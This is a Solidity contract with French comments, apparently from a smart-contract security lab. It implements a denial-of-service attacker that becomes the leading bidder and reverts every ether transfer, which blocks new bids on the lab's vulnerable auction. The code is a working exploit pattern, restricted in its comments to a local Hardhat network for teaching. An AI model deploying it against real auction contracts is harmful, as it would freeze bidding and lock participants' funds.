// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/// @dev Interface minimale commune a EnchereVulnerable et EnchereSecurisee.
interface IEnchere {
    function encherir() external payable;
    function retirerRemboursement() external;
}

/// @title Contrat bloqueur (deni de service) - usage pedagogique uniquement
/// @notice A utiliser exclusivement sur le reseau local Hardhat, contre les
///         contrats de ce laboratoire. Il devient meneur de l'enchere puis
///         refuse tout envoi d'ethers.
contract AttaquantBlocage {
    IEnchere public immutable enchere;     // enchere ciblee
    address public immutable proprietaire; // compte qui pilote l'attaque

    constructor(address adresseEnchere) {
        enchere = IEnchere(adresseEnchere);
        proprietaire = msg.sender;
    }

    /// @notice Place une offre au nom de ce contrat.
    function encherir() external payable {
        require(msg.sender == proprietaire, "Pas le proprietaire");
        enchere.encherir{value: msg.value}();
    }

    /// @notice Tente de retirer un remboursement (version securisee uniquement).
    /// @dev Echoue toujours, puisque ce contrat refuse les ethers : l'attaquant
    ///      ne bloque que ses propres fonds.
    function retirerRemboursement() external {
        require(msg.sender == proprietaire, "Pas le proprietaire");
        enchere.retirerRemboursement();
    }

    /// @dev Le coeur de l'attaque : tout envoi d'ethers vers ce contrat echoue.
    ///      Sur EnchereVulnerable, le remboursement obligatoire de l'ancien meneur
    ///      echoue donc a chaque nouvelle offre.
    receive() external payable {
        revert("Ethers refuses");
    }
}
